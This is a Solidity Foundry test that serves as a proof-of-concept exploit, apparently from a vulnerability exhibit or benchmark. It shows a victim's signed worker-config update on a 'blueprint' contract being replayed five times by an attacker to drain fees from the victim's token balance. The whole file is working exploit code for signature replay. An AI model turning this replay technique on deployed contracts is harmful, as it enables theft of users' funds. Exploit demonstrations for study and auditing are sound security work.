// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_391_L08_r1 is ExhibitHarness {
    uint256 internal constant VICTIM_PK = 0xA11CE;
    uint256 internal constant CREATE_COST = 100e18;
    uint256 internal constant UPDATE_COST = 1; // dust
    uint256 internal constant REPLAYS = 5;

    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER = "server";
    string internal constant UPDATED = "updatedConfig";
    string internal constant SIGN_SERVER = "app.crestal.network";

    address internal victim;
    address internal attacker = address(0xB0B);
    address internal worker = address(0xCAFE);
    bytes32 internal pid;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        pid = keccak256("exploit-project");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _fundVictim();

        bytes32 requestID = _createAgent();
        _workerFlow(requestID);

        bytes memory sig = _signUpdate();
        uint256 balBefore = mockToken.balanceOf(victim);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, UPDATED, sig
        );

        for (uint256 i = 0; i < REPLAYS; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), pid, requestID, UPDATED, sig
            );
        }

        uint256 balAfter = mockToken.balanceOf(victim);
        assertGe(balBefore - balAfter, UPDATE_COST, "victim lost no funds");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _fundVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent() private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            pid, PROPOSAL, address(0), SERVER, address(mockToken)
        );
    }

    function _workerFlow(bytes32 requestID) private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, requestID, "proof");
    }

    function _signUpdate() private returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, UPDATED, SIGN_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }
}
